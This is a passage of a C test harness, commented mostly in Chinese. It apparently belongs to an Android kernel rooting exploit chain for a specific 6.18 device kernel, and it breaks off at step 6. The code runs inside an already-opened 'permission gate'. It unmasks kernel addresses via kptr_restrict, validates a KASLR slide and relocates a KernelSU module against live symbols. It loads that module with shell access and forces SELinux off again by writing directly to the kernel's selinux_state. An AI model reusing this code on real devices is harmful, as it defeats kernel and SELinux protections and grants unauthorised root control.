/*
 * ksu_gate.inc — KernelSU 加载门测试（G1/G2/G3 共用）
 *
 * 在调用者已打开权限门（static_call keys 旁路 + selinux permissive）的窗口内：
 *   1. kptr_restrict: 读原值 -> 写 0 -> 复制 /proc/kallsyms（真实地址）-> 写回 2
 *   2. 由 kallsyms 生成 syms.txt（link = runtime - slide），核对已知 link 地址
 *   3. ko_patch_new manager_raw.ko -> manager_patched.ko（PATCHED/MISSING=0，
 *      vermagic 精确、无 UND 符号）
 *   4. 通道 A（ksud 负责 late-load）：kernelsu 未 Live 时 exec ksud/libksud.so
 *      `late-load --allow-shell --kmi android17-6.18-kg5 [--package-name <pkg>]`，
 *      轮询 /proc/modules 确认 kernelsu Live；已 Live 时跳过
 *      通道 B 兼容核对：kernelsu 已 Live 后 init_module(manager_patched.ko, "allow_shell=1")
 *      与 init_module(lko.ko, "allow_shell=1") 均预期 -EEXIST
 *   5. init_module(t769c.ko, "") -> 预期 0（真实 LOADED）-> /proc/modules Live
 *      delete_module("t769c", O_NONBLOCK) -> 预期 0
 *   6. 辅助原语核对：/proc/iomem 真实地址、/proc/self/pagemap PFN、
 *      bpf(BPF_MAP_CREATE)
 *
 * 需要调用者已定义 logmsg()。返回失败项计数（0=全部通过）。
 */
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <dirent.h>
#include <unistd.h>

#ifndef __NR_init_module
#define __NR_init_module 105
#endif
#ifndef __NR_delete_module
#define __NR_delete_module 106
#endif
#ifndef __NR_bpf
#define __NR_bpf 280
#endif

#define KG_DIR_DEFAULT "/data/local/tmp/ksu_gate"
#define KG_SLOTS 1024
#define KG_MAX_SYMS 512
#define KG_LINK_BPF_CAPABLE 0xffffffc08024d94cULL
#define KG_LINK_BPF_CAPSET  0xffffffc0806993b0ULL
/* selinux_state 内核镜像数据 link = 0xffffffc080000000 + (pa_base+0x299a000 对应镜像偏移 0x299a630) */
#define KG_LINK_SELINUX_ST  0xffffffc08299a630ULL
/* 6.18.21 PYB110 KASLR slide window (from 143204-profile-g5489049a8442.json,
 * validated on this device): slide in [slide_min, slide_max), 2 MiB aligned. */
#define KG_SLIDE_MIN    0xf8fe00000ULL
#define KG_SLIDE_MAX    0x2eafa00000ULL
#define KG_SLIDE_ALIGN  0x200000ULL
#include "ksu_syms_link.inc"

static inline void kg_dsb_ish(void) { __asm__ __volatile__("dsb ish" ::: "memory"); }
static inline void kg_isb(void) { __asm__ __volatile__("isb" ::: "memory"); }
static int kg_fail;
static const char *kg_memmem(const char *hay, size_t hlen, const char *needle);
static void kg_check(int cond, const char *name) {
    if (cond) logmsg("KSUGATE CHECK PASS %s", name);
    else { logmsg("KSUGATE CHECK FAIL %s", name); kg_fail++; }
}

static const char *kg_dir(void) {
    const char *d = getenv("KSU_GATE_DIR");
    return (d && *d) ? d : KG_DIR_DEFAULT;
}

static int kg_read_file(const char *path, char **out, size_t *outlen) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -errno;
    size_t cap = 1 << 20, len = 0;
    char *buf = malloc(cap);
    if (!buf) { close(fd); return -ENOMEM; }
    for (;;) {
        if (len == cap) {
            if (cap >= (64u << 20)) { free(buf); close(fd); return -EFBIG; }
            cap <<= 1;
            char *nb = realloc(buf, cap);
            if (!nb) { free(buf); close(fd); return -ENOMEM; }
            buf = nb;
        }
        ssize_t n = read(fd, buf + len, cap - len);
        if (n < 0) { if (errno == EINTR) continue; int e = errno; free(buf); close(fd); return -e; }
        if (n == 0) break;
        len += (size_t)n;
    }
    close(fd);
    *out = buf; *outlen = len;
    return 0;
}

static int kg_write_str(const char *path, const char *s) {
    int fd = open(path, O_WRONLY);
    if (fd < 0) return -errno;
    ssize_t n = write(fd, s, strlen(s));
    int e = (n < 0) ? -errno : 0;
    close(fd);
    return e;
}

static int kg_read_int_file(const char *path, long *val) {
    char *b = NULL; size_t n = 0;
    int r = kg_read_file(path, &b, &n);
    if (r < 0) return r;
    if (n == 0) { free(b); return -EIO; }
    b[n < 63 ? n : 63] = 0;
    *val = strtol(b, NULL, 10);
    free(b);
    return 0;
}

static uint64_t kg_hash(const char *s) {
    uint64_t h = 1469598103934665603ULL;
    for (; *s; s++) { h ^= (unsigned char)*s; h *= 1099511628211ULL; }
    return h;
}

struct kg_und {
    char name[160];
    uint64_t addr;
    int found;
    int dups;
};

static int kg_parse_kallsyms_line(const char *p, const char *end, uint64_t *addr,
                                  char *name, size_t ncap) {
    /* "hexaddr type name[\t[mod]]" */
    const char *q = p;
    uint64_t a = 0; int digits = 0;
    while (q < end && *q != ' ' && *q != '\t') {
        int v;
        if (*q >= '0' && *q <= '9') v = *q - '0';
        else if (*q >= 'a' && *q <= 'f') v = *q - 'a' + 10;
        else if (*q >= 'A' && *q <= 'F') v = *q - 'A' + 10;
        else return -1;
        a = (a << 4) | (uint64_t)v;
        digits++; q++;
    }
    if (digits == 0 || q >= end) return -1;
    while (q < end && (*q == ' ' || *q == '\t')) q++;
    if (q >= end) return -1;
    q++; /* type char */
    if (q >= end || (*q != ' ' && *q != '\t')) return -1;
    while (q < end && (*q == ' ' || *q == '\t')) q++;
    size_t i = 0;
    while (q < end && *q != '\n' && *q != ' ' && *q != '\t' && i + 1 < ncap)
        name[i++] = *q++;
    name[i] = 0;
    if (i == 0) return -1;
    *addr = a;
    return 0;
}

/* 返回 1=found&Live, 0=not found, -1=found not Live; line 输出该行 */
static int kg_module_state(const char *want, char *line, size_t lcap) {
    char *b = NULL; size_t n = 0;
    int r = kg_read_file("/proc/modules", &b, &n);
    if (r < 0) return 0;
    int found = 0;
    size_t i = 0;
    while (i < n) {
        size_t j = i;
        while (j < n && b[j] != '\n') j++;
        size_t len = j - i;
        size_t wl = strlen(want);
        if (len > wl && memcmp(b + i, want, wl) == 0 && b[i + wl] == ' ') {
            found = 1;
            if (line && lcap) {
                size_t cp = len < lcap - 1 ? len : lcap - 1;
                memcpy(line, b + i, cp); line[cp] = 0;
            }
            /* state word: find " Live" or " Coming"/" Going" */
            if (len >= 5 && kg_memmem(b + i, len, " Live")) { free(b); return 1; }
            free(b); return -1;
        }
        i = j + 1;
    }
    free(b);
    return found ? -1 : 0;
}

static long kg_init_file(const char *path, const char *args, int *err_out) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) { *err_out = errno; return -2; }
    struct stat st;
    if (fstat(fd, &st) != 0) { int e = errno; close(fd); *err_out = e; return -3; }
    void *buf = mmap(NULL, (size_t)st.st_size, PROT_READ, MAP_PRIVATE, fd, 0);
    close(fd);
    if (buf == MAP_FAILED) { *err_out = errno; return -4; }
    errno = 0;
    long rc = syscall(__NR_init_module, buf, (unsigned long)st.st_size, args);
    int e = errno;
    munmap(buf, (size_t)st.st_size);
    *err_out = e;
    return rc;
}

/* Scan /data/app/<lvl1>/<pkg>-<hash>/lib/arm64{,-v8a}/libksud.so for the
 * manager userland component; derive package name (strip "-<hash>"). */
static int kg_scan_app_libksud(char *exe, size_t execap, char *pkg, size_t pkgcap) {
    DIR *d = opendir("/data/app");
    if (!d) return -1;
    int found = -1;
    struct dirent *de;
    while ((de = readdir(d)) != NULL && found != 0) {
        if (de->d_name[0] == '.') continue;
        char lvl1[512];
        snprintf(lvl1, sizeof(lvl1), "/data/app/%s", de->d_name);
        DIR *d2 = opendir(lvl1);
        if (!d2) continue;
        struct dirent *de2;
        while ((de2 = readdir(d2)) != NULL) {
            if (de2->d_name[0] == '.') continue;
            char cand[768];
            int hit = 0;
            for (int a = 0; a < 2 && !hit; a++) {
                snprintf(cand, sizeof(cand), "%s/%s/lib/%s/libksud.so",
                         lvl1, de2->d_name, a == 0 ? "arm64" : "arm64-v8a");
                struct stat sst;
                if (access(cand, X_OK) == 0 && stat(cand, &sst) == 0 &&
                    sst.st_size > (1 << 20))
                    hit = 1;
            }
            if (hit) {
                if (exe && execap) snprintf(exe, execap, "%s", cand);
                if (pkg && pkgcap) {
                    char nm[256];
                    snprintf(nm, sizeof(nm), "%s", de2->d_name);
                    char *dash = strrchr(nm, '-');
                    if (dash) *dash = 0;
                    snprintf(pkg, pkgcap, "%s", nm);
                }
                found = 0;
                break;
            }
        }
        closedir(d2);
    }
    closedir(d);
    return found;
}

static int kg_wait_module_live(const char *name, int polls) {
    for (int i = 0; i < polls; i++) {
        if (kg_module_state(name, NULL, 0) == 1) return i;
        usleep(50000);
    }
    return -1;
}

/* Derive the KernelSU KMI id from osrelease, e.g.
 * "6.18.21-android17-5-g5489049a8442-ab16881216-4k" -> "android17-6.18-kg5".
 * FinaSU splits its 6.18 modules by kg generation {5,6}; pick the largest
 * generation <= current (latest when the release has no generation), as
 * done by the 143204 umh-61821 helper. Fallback: android17-6.18-kg5. */
static void kg_derive_kmi(const char *rel, char *out, size_t cap) {
    int maj = 0, min = 0, android = 0, gen = -1;
    const char *p = strstr(rel, "-android");
    if (sscanf(rel, "%d.%d", &maj, &min) == 2 && p != NULL) {
        if (sscanf(p, "-android%d-%d-", &android, &gen) != 2) {
            if (sscanf(p, "-android%d-", &android) != 1) android = 0;
            gen = -1;
        }
        if (android > 0) {
            int kg;
            if (android == 17 && maj == 6 && min == 18) {
                if (gen < 0) kg = 6;
                else if (gen >= 6) kg = 6;
                else kg = 5;
            } else {
                kg = (gen < 0 || gen < 5) ? 5 : (gen > 6 ? 6 : gen);
            }
            snprintf(out, cap, "android%d-%d.%d-kg%d", android, maj, min, kg);
            return;
        }
    }
    snprintf(out, cap, "%s", "android17-6.18-kg5");
}

/* Channel A: let ksud handle the late-load (/data/adb/ksud if present, else
 * the manager's libksud.so). ksud reads /proc/kallsyms (kptr_restrict=1,
 * CAP_SYSLOG via the patched LSM capable static calls), resolves and loads its
 * embedded kernelsu.ko with allow_shell=1, installs userspace tools. The outer
 * process may exit before its worker finishes, so poll /proc/modules. */
static int kg_ksud_late_load(void) {
    char exe[800], pkg[256];
    exe[0] = 0; pkg[0] = 0;
    (void)kg_scan_app_libksud(NULL, 0, pkg, sizeof(pkg));
    static const char *fixed[] = { "/data/adb/ksud", "/data/adb/ksu/bin/ksud" };
    for (size_t i = 0; i < sizeof(fixed) / sizeof(fixed[0]); i++) {
        if (access(fixed[i], X_OK) == 0) { snprintf(exe, sizeof(exe), "%s", fixed[i]); break; }
    }
    if (!exe[0] && kg_scan_app_libksud(exe, sizeof(exe), pkg, sizeof(pkg)) != 0) {
        logmsg("KSUGATE ksud not found (/data/adb/ksud or /data/app/*/*/lib/arm64/libksud.so)");
        return -1;
    }
    char kmi[64];
    {
        char *rb = NULL; size_t rn = 0;
        char rel[128] = "";
        if (kg_read_file("/proc/sys/kernel/osrelease", &rb, &rn) == 0) {
            size_t l = 0;
            while (l < rn && l + 1 < sizeof(rel) && rb[l] != '\n' && rb[l] != '\r') {
                rel[l] = rb[l]; l++;
            }
            rel[l] = 0;
            free(rb);
        }
        kg_derive_kmi(rel, kmi, sizeof(kmi));
        logmsg("KSUGATE kmi derived=%s (osrelease=%s)", kmi, rel);
    }
    logmsg("KSUGATE ksud late-load: exe=%s pkg=%s kmi=%s", exe, pkg[0] ? pkg : "(default)", kmi);
    pid_t pid = fork();
    if (pid == 0) {
        int lf = open("/dev/null", O_WRONLY);
        if (lf >= 0) { dup2(lf, 1); dup2(lf, 2); close(lf); }
        if (pkg[0])
            execl(exe, "ksud", "late-load", "--allow-shell", "--kmi", kmi,
                  "--package-name", pkg, (char *)NULL);
        else
            execl(exe, "ksud", "late-load", "--allow-shell", "--kmi", kmi,
                  (char *)NULL);
        _exit(127);
    }
    if (pid < 0) { logmsg("KSUGATE ksud fork failed errno=%d", errno); return -1; }
    int wi = kg_wait_module_live("kernelsu", 80);
    int st = 0;
    pid_t w = waitpid(pid, &st, WNOHANG);
    for (int i = 0; i < 25; i++) {
        int st2;
        if (waitpid(-1, &st2, WNOHANG) <= 0) break;
        usleep(20000);
    }
    logmsg("KSUGATE ksud late-load: live_poll=%d waitpid=%d exit=%d",
           wi, (int)w, (w == pid && WIFEXITED(st)) ? WEXITSTATUS(st) : -1);
    return (wi >= 0) ? 0 : -1;
}

static int kg_count_und(const unsigned char *d, size_t len) {
    if (len < 64 || memcmp(d, "\x7f""ELF", 4) != 0) return -1;
    uint64_t shoff; uint16_t shentsize, shnum;
    memcpy(&shoff, d + 0x28, 8);
    memcpy(&shentsize, d + 0x3a, 2);
    memcpy(&shnum, d + 0x3c, 2);
    if (shentsize != 64 || shoff + (uint64_t)shnum * 64 > len) return -1;
    const unsigned char *sym = NULL, *str = NULL;
    size_t symsz = 0, strsz = 0;
    for (int i = 1; i < shnum; i++) {
        const unsigned char *s = d + shoff + (size_t)i * 64;
        uint32_t type, link; uint64_t off, sz;
        memcpy(&type, s + 4, 4);
        memcpy(&off, s + 0x18, 8);
        memcpy(&sz, s + 0x20, 8);
        memcpy(&link, s + 0x28, 4);
        if (type == 2 && link < shnum) {
            sym = d + off; symsz = (size_t)sz;
            const unsigned char *ls = d + shoff + (size_t)link * 64;
            uint64_t loff, lsz;
            memcpy(&loff, ls + 0x18, 8);
            memcpy(&lsz, ls + 0x20, 8);
            str = d + loff; strsz = (size_t)lsz;
        }
    }
    if (!sym || !str) return -1;
    int und = 0;
    for (size_t o = 0; o + 24 <= symsz; o += 24) {
        uint32_t nameoff; uint16_t shndx;
        memcpy(&nameoff, sym + o, 4);
        memcpy(&shndx, sym + o + 6, 2);
        if (shndx == 0 && nameoff != 0 && nameoff < strsz) {
            const char *nm = (const char *)(str + nameoff);
            if (nm[0]) und++;
        }
    }
    return und;
}

static const char *kg_memmem(const char *hay, size_t hlen, const char *needle) {
    size_t nlen = strlen(needle);
    if (nlen == 0 || hlen < nlen) return NULL;
    for (size_t i = 0; i + nlen <= hlen; i++)
        if (memcmp(hay + i, needle, nlen) == 0) return hay + i;
    return NULL;
}

static int ksu_gate_tests(uint64_t slide, const char *tag, volatile uint8_t *enf) {
    kg_fail = 0;
    char dir[256];
    snprintf(dir, sizeof(dir), "%s", kg_dir());
    char p_kallsyms[320], p_syms[320], p_log[320], p_raw[320], p_out[320];
    char p_lko[320], p_t769c[320], p_unds[320], p_patch[320];
    snprintf(p_kallsyms, sizeof(p_kallsyms), "%s/kallsyms.txt", dir);
    snprintf(p_syms, sizeof(p_syms), "%s/syms.txt", dir);
    snprintf(p_log, sizeof(p_log), "%s/ko_patch.log", dir);
    snprintf(p_raw, sizeof(p_raw), "%s/manager_raw.ko", dir);
    snprintf(p_out, sizeof(p_out), "%s/manager_patched.ko", dir);
    snprintf(p_lko, sizeof(p_lko), "%s/lko.ko", dir);
    snprintf(p_t769c, sizeof(p_t769c), "%s/t769c.ko", dir);
    snprintf(p_unds, sizeof(p_unds), "%s/manager_undsyms.txt", dir);
    snprintf(p_patch, sizeof(p_patch), "%s/ko_patch_new", dir);

    long enforce = -1;
    kg_read_int_file("/sys/fs/selinux/enforce", &enforce);
    logmsg("KSUGATE[%s] start uid=%d euid=%d enforce=%ld slide=0x%llx dir=%s",
           tag ? tag : "?", (int)getuid(), (int)geteuid(), enforce,
           (unsigned long long)slide, dir);
    kg_check(enforce == 0, "gate_enforcing_0");
    {
        int sok = (slide >= KG_SLIDE_MIN && slide < KG_SLIDE_MAX &&
                   (slide & (KG_SLIDE_ALIGN - 1ULL)) == 0);
        logmsg("KSUGATE slide bounds/align: slide=0x%llx [0x%llx,0x%llx) align=0x%llx ok=%d",
               (unsigned long long)slide, (unsigned long long)KG_SLIDE_MIN,
               (unsigned long long)KG_SLIDE_MAX, (unsigned long long)KG_SLIDE_ALIGN, sok);
        kg_check(sok, "slide_bounds_align");
    }

    int kg_fast = (getenv("KSU_GATE_FULL") == NULL);
    if (kg_fast) {
        /* 快速路径：跳过 /proc/kallsyms（23MB 读+写）与 478k 行解析。240 个 undef
         * 符号的 link 地址由内嵌表给出（runtime = link + slide），与 ko_patch 的
         * syms.txt 输入格式一致；slide 已由调用方（kimage_vaddr/keys 槽位）校验。 */
        FILE *sf = fopen(p_syms, "w");
        int written = 0, badrange = 0;
        if (sf) {
            for (int i = 0; i < KG_SYMS_LINK_N; i++) {
                uint64_t link = kg_syms_link[i].link;
                if (link < 0xffffff8000000000ULL || link >= 0xffffffd000000000ULL) { badrange++; continue; }
                fprintf(sf, "%s 0x%llx\n", kg_syms_link[i].name, (unsigned long long)link);
                written++;
            }
            fclose(sf);
        }
        logmsg("KSUGATE fast: syms.txt written=%d badrange=%d (skip kallsyms) path=%s", written, badrange, p_syms);
        kg_check(sf != NULL && written == KG_SYMS_LINK_N && badrange == 0, "syms_written");
    } else {
    /* ---- 1. kptr_restrict -> kallsyms ---- */
    long kptr_orig = -1;
    int r = kg_read_int_file("/proc/sys/kernel/kptr_restrict", &kptr_orig);
    logmsg("KSUGATE kptr_restrict read rc=%d val=%ld", r, kptr_orig);
    int wr0 = kg_write_str("/proc/sys/kernel/kptr_restrict", "0\n");
    long kptr_now = -1;
    kg_read_int_file("/proc/sys/kernel/kptr_restrict", &kptr_now);
    logmsg("KSUGATE kptr_restrict write 0 rc=%d readback=%ld", wr0, kptr_now);
    kg_check(wr0 == 0 && kptr_now == 0, "kptr_write_0");

    char *ks = NULL; size_t kslen = 0;
    int kr = kg_read_file("/proc/kallsyms", &ks, &kslen);
    logmsg("KSUGATE kallsyms read rc=%d len=%zu", kr, kslen);
    kg_check(kr == 0 && kslen > 100000, "kallsyms_read");
    if (kr == 0) {
        int wfd = open(p_kallsyms, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        ssize_t wn = wfd >= 0 ? write(wfd, ks, kslen) : -1;
        if (wfd >= 0) close(wfd);
        logmsg("KSUGATE kallsyms copy fd=%d write=%zd errno=%d", wfd, wn, errno);
    }
    /* restore kptr_restrict immediately */
    int wr2 = kg_write_str("/proc/sys/kernel/kptr_restrict", "2\n");
    long kptr_rb = -1;
    kg_read_int_file("/proc/sys/kernel/kptr_restrict", &kptr_rb);
    logmsg("KSUGATE kptr_restrict restore 2 rc=%d readback=%ld", wr2, kptr_rb);
    kg_check(wr2 == 0 && kptr_rb == 2, "kptr_restore_2");
    /* verify kallsyms hides addresses again */
    {
        char *k2 = NULL; size_t n2 = 0;
        int r2 = kg_read_file("/proc/kallsyms", &k2, &n2);
        int hidden = 0;
        if (r2 == 0 && n2 > 0) {
            size_t lim = n2 < 4096 ? n2 : 4096;
            hidden = 1;
            for (size_t i = 0; i < lim; i++) {
                if (k2[i] == '\n') {
                    /* check first line address is zero */
                    uint64_t a; char nm[128];
                    if (kg_parse_kallsyms_line(k2, k2 + i, &a, nm, sizeof(nm)) == 0 && a != 0)
                        hidden = 0;
                    break;
                }
            }
        }
        logmsg("KSUGATE kallsyms after restore: read rc=%d hidden=%d", r2, hidden);
        kg_check(r2 == 0 && hidden, "kallsyms_hidden_after_restore");
        free(k2);
    }

    /* ---- 2. parse kallsyms -> syms.txt ---- */
    if (kr == 0) {
        char *ul = NULL; size_t ulen = 0;
        int ur = kg_read_file(p_unds, &ul, &ulen);
        struct kg_und *unds = calloc(KG_MAX_SYMS, sizeof(*unds));
        int nund = 0;
        if (ur == 0 && unds) {
            size_t i = 0;
            while (i < ulen && nund < KG_MAX_SYMS) {
                size_t j = i;
                while (j < ulen && ul[j] != '\n' && ul[j] != '\r') j++;
                size_t l = j - i;
                if (l > 0 && l < sizeof(unds[0].name)) {
                    memcpy(unds[nund].name, ul + i, l);
                    unds[nund].name[l] = 0;
                    nund++;
                }
                i = j + 1;
            }
        }
        free(ul);
        int *ht = malloc(sizeof(int) * KG_SLOTS);
        if (ht) for (int i = 0; i < KG_SLOTS; i++) ht[i] = -1;
        for (int i = 0; ht && i < nund; i++) {
            uint64_t h = kg_hash(unds[i].name) & (KG_SLOTS - 1);
            while (ht[h] != -1) h = (h + 1) & (KG_SLOTS - 1);
            ht[h] = i;
        }
        long lines = 0, nonzero = 0, dup_und = 0;
        uint64_t a_capable = 0, a_capset = 0, a_selinux = 0;
        size_t pos = 0;
        while (pos < kslen) {
            size_t e = pos;
            while (e < kslen && ks[e] != '\n') e++;
            uint64_t a; char nm[160];
            if (kg_parse_kallsyms_line(ks + pos, ks + e, &a, nm, sizeof(nm)) == 0) {
                lines++;
                if (a) {
                    nonzero++;
                    if (!a_capable && strcmp(nm, "bpf_lsm_capable") == 0) a_capable = a;
                    if (!a_capset && strcmp(nm, "bpf_lsm_capset") == 0) a_capset = a;
                    if (!a_selinux && strcmp(nm, "selinux_state") == 0) a_selinux = a;
                    if (ht) {
                        uint64_t h = kg_hash(nm) & (KG_SLOTS - 1);
                        while (ht[h] != -1) {
                            struct kg_und *u = &unds[ht[h]];
                            if (strcmp(u->name, nm) == 0) {
                                if (!u->found) { u->addr = a; u->found = 1; }
                                else u->dups++;
                                break;
                            }
                            h = (h + 1) & (KG_SLOTS - 1);
                        }
                    }
                }
            }
            pos = e + 1;
        }
        int found = 0, missing = 0;
        for (int i = 0; i < nund; i++) {
            if (unds[i].found) { found++; if (unds[i].dups) dup_und += unds[i].dups; }
            else { missing++; if (missing <= 8) logmsg("KSUGATE und missing: %s", unds[i].name); }
        }
        logmsg("KSUGATE kallsyms lines=%ld nonzero=%ld und=%d found=%d missing=%d dups=%ld",
               lines, nonzero, nund, found, missing, dup_und);
        kg_check(nonzero > 100000 && nund > 0 && missing == 0, "kallsyms_parse_syms");

        if (a_capable) {
            uint64_t link = a_capable - slide;
            logmsg("KSUGATE xcheck bpf_lsm_capable runtime=0x%llx link=0x%llx expect=0x%llx %s",
                   (unsigned long long)a_capable, (unsigned long long)link,
                   (unsigned long long)KG_LINK_BPF_CAPABLE,
                   link == KG_LINK_BPF_CAPABLE ? "OK" : "MISMATCH");
            kg_check(link == KG_LINK_BPF_CAPABLE, "xcheck_bpf_lsm_capable");
        } else {
            logmsg("KSUGATE xcheck bpf_lsm_capable NOT FOUND in kallsyms");
        }
        if (a_capset) {
            uint64_t link = a_capset - slide;
            logmsg("KSUGATE xcheck bpf_lsm_capset runtime=0x%llx link=0x%llx expect=0x%llx %s",
                   (unsigned long long)a_capset, (unsigned long long)link,
                   (unsigned long long)KG_LINK_BPF_CAPSET,
                   link == KG_LINK_BPF_CAPSET ? "OK" : "MISMATCH");
            kg_check(link == KG_LINK_BPF_CAPSET, "xcheck_bpf_lsm_capset");
        }
        if (a_selinux) {
            uint64_t link = a_selinux - slide;
            logmsg("KSUGATE xcheck selinux_state runtime=0x%llx link=0x%llx expect=0x%llx %s",
                   (unsigned long long)a_selinux, (unsigned long long)link,
                   (unsigned long long)KG_LINK_SELINUX_ST,
                   link == KG_LINK_SELINUX_ST ? "OK" : "MISMATCH");
            kg_check(link == KG_LINK_SELINUX_ST, "xcheck_selinux_state");
        }

        FILE *sf = fopen(p_syms, "w");
        int written = 0, badrange = 0;
        if (sf) {
            for (int i = 0; i < nund; i++) {
                if (!unds[i].found) continue;
                uint64_t link = unds[i].addr - slide;
                if (unds[i].addr <= slide || link < 0xffffff8000000000ULL ||
                    link >= 0xffffffd000000000ULL) {
                    badrange++;
                    if (badrange <= 4)
                        logmsg("KSUGATE sym badrange %s runtime=0x%llx link=0x%llx",
                               unds[i].name, (unsigned long long)unds[i].addr,
                               (unsigned long long)link);
                    continue;
                }
                fprintf(sf, "%s 0x%llx\n", unds[i].name, (unsigned long long)link);
                written++;
            }
            fclose(sf);
        }
        logmsg("KSUGATE syms.txt written=%d badrange=%d path=%s", written, badrange, p_syms);
        kg_check(sf != NULL && written == nund && badrange == 0 && nund > 0, "syms_written");
        free(ht);
        free(unds);
    }
    free(ks);
    }

    /* ---- 3. ko_patch manager_raw.ko ---- */
    char rel[128] = {0};
    {
        char *rb = NULL; size_t rn = 0;
        if (kg_read_file("/proc/sys/kernel/osrelease", &rb, &rn) == 0) {
            size_t l = 0;
            while (l < rn && l + 1 < sizeof(rel) && rb[l] != '\n') { rel[l] = rb[l]; l++; }
            rel[l] = 0;
            free(rb);
        }
        logmsg("KSUGATE osrelease=%s", rel);
        {
            char kmi_dbg[64];
            kg_derive_kmi(rel, kmi_dbg, sizeof(kmi_dbg));
            logmsg("KSUGATE kmi derived=%s (from osrelease)", kmi_dbg);
        }
    }
    char slide_str[32];
    snprintf(slide_str, sizeof(slide_str), "0x%llx", (unsigned long long)slide);
    {
        pid_t pid = fork();
        if (pid == 0) {
            int lf = open(p_log, O_WRONLY | O_CREAT | O_TRUNC, 0644);
            if (lf >= 0) { dup2(lf, 1); dup2(lf, 2); close(lf); }
            execl(p_patch, "ko_patch_new", p_raw, p_out, p_syms, slide_str, rel, (char *)NULL);
            _exit(127);
        }
        int st = 0;
        if (pid > 0) waitpid(pid, &st, 0);
        int ex = WIFEXITED(st) ? WEXITSTATUS(st) : -1;
        char *lg = NULL; size_t ln = 0;
        int lr = kg_read_file(p_log, &lg, &ln);
        int patched = -1, missing = -1;
        if (lr == 0 && lg) {
            const char *pp = kg_memmem(lg, ln, "PATCHED=");
            if (pp) sscanf(pp, "PATCHED=%d MISSING=%d", &patched, &missing);
            const char *mm = kg_memmem(lg, ln, "MISSING_SYM=");
            if (mm) {
                size_t l = 0;
                while (mm + l < lg + ln && mm[l] != '\n' && l < 120) l++;
                logmsg("KSUGATE ko_patch first missing: %.*s", (int)l, mm);
            }
        }
        logmsg("KSUGATE ko_patch exit=%d PATCHED=%d MISSING=%d loglen=%zu",
               ex, patched, missing, ln);
        free(lg);
        kg_check(ex == 0 && patched > 0 && missing == 0, "ko_patch_ok");
    }
    {
        char *ob = NULL; size_t on = 0;
        int orr = kg_read_file(p_out, &ob, &on);
        int und = (orr == 0) ? kg_count_und((const unsigned char *)ob, on) : -1;
        char vexp[320];
        snprintf(vexp, sizeof(vexp), "vermagic=%s SMP preempt mod_unload modversions aarch64", rel);
        int hasver = (orr == 0 && ob) ? (kg_memmem(ob, on, vexp) != NULL) : 0;
        logmsg("KSUGATE patched.ko read=%d size=%zu und=%d vermagic_exact=%d",
               orr, on, und, hasver);
        kg_check(orr == 0 && on > 100000 && und == 0 && hasver, "patched_ko_valid");
        free(ob);
    }

    /* ---- 4. 通道 A：由 ksud 负责 late-load 加载 kernelsu.ko ----
     * kernelsu 未 Live 时 exec ksud（/data/adb/ksud 或管理器 libksud.so）
     * `late-load --allow-shell --kmi android17-6.18-kg5 [--package-name <pkg>]`，由 ksud
     * 读 kallsyms、重定位并 init_module(ko,"allow_shell=1")、安装用户态组件；轮询
     * /proc/modules 确认 kernelsu Live。已 Live 的 boot 跳过。
     * 通道 B 兼容核对：kernelsu 已 Live 后 init_module(manager_patched.ko/lko.ko) 预期 EEXIST。 */
    {
        char ml0[256] = {0};
        int st0 = kg_module_state("kernelsu", ml0, sizeof(ml0));
        if (st0 == 1) {
            logmsg("KSUGATE kernelsu already live before late-load [%s] (skip ksud late-load)", ml0);
            kg_check(1, "ksud_late_load_live");
        } else {
            int krc = kg_ksud_late_load();
            char ml1[256] = {0};
            int st1 = kg_module_state("kernelsu", ml1, sizeof(ml1));
            logmsg("KSUGATE ksud late-load rc=%d kernelsu_live=%d [%s]", krc, st1 == 1, ml1);
            kg_check(krc == 0 && st1 == 1, "ksud_late_load_live");
        }

        /* 通道 A 的 ksud late-load 会让 KernelSU 把 SELinux 恢复为 Enforcing
         * （dmesg: "KernelSU: Permissive SELinux, enforcing"）；随后 shell 域下的
         * init_module / iomem / bpf / error_log 会被 SELinux 拒绝（EACCES）。
         * 通过已映射的 selinux_state 重新置 enforcing=0 再继续后续检查。 */
        if (enf) {
            *enf = 0;
            kg_dsb_ish();
            long enf_rb = -1;
            kg_read_int_file("/sys/fs/selinux/enforce", &enf_rb);
            logmsg("KSUGATE re-assert enforcing=0 after channel A (readback=%ld)", enf_rb);
        }

        int e2 = 0;
        long rc2 = kg_init_file(p_out, "allow_shell=1", &e2);
        char ml2[256] = {0};
        int st2 = kg_module_state("kernelsu", ml2, sizeof(ml2));
        logmsg("KSUGATE init_module(manager_patched) rc=%ld errno=%d (%s) kernelsu_live=%d [%s]",
               rc2, e2, strerror(e2), st2 == 1, ml2);
        kg_check((rc2 == -1 && e2 == EEXIST) || rc2 == 0, "init_manager_patched_gate");
        kg_check(st2 == 1, "kernelsu_live");

        int e1 = 0;
        long rc1 = kg_init_file(p_lko, "allow_shell=1", &e1);
        char ml[256] = {0};
        int st1 = kg_module_state("kernelsu", ml, sizeof(ml));
        logmsg("KSUGATE init_module(lko) rc=%ld errno=%d (%s) kernelsu_live=%d [%s]",
               rc1, e1, strerror(e1), st1 == 1, ml);
        kg_check((rc1 == -1 && e1 == EEXIST) || rc1 == 0, "init_lko_gate");
        kg_check(st1 == 1, "kernelsu_live_after");
    }

    /* ---- 5. init_module(t769c.ko) -> LOADED -> delete_module ---- */
    {
        int e3 = 0;
        long rc3 = kg_init_file(p_t769c, "", &e3);
        logmsg("KSUGATE init_module(t769c) rc=%ld errno=%d (%s)", rc3, e3, strerror(e3));
        kg_check(rc3 == 0, "init_t769c_loaded");
        char ml[256] = {0};
        int st = kg_module_state("t769c", ml, sizeof(ml));
        struct stat sst;
        int sysfs = (stat("/sys/module/t769c", &sst) == 0);
        logmsg("KSUGATE t769c state=%d sysfs=%d [%s]", st, sysfs, ml);
        kg_check(st == 1 && sysfs, "t769c_live");
        errno = 0;
        long drc = syscall(__NR_delete_module, "t769c", O_NONBLOCK);
        int de = errno;
        char ml2[256] = {0};
        int st2 = kg_module_state("t769c", ml2, sizeof(ml2));
        logmsg("KSUGATE delete_module(t769c) rc=%ld errno=%d (%s) state_after=%d",
               drc, de, strerror(de), st2);
        kg_check(drc == 0 && st2 == 0, "t769c_deleted");
    }

    /* ---- 6. auxiliary primitives under the gate ---- */
    {
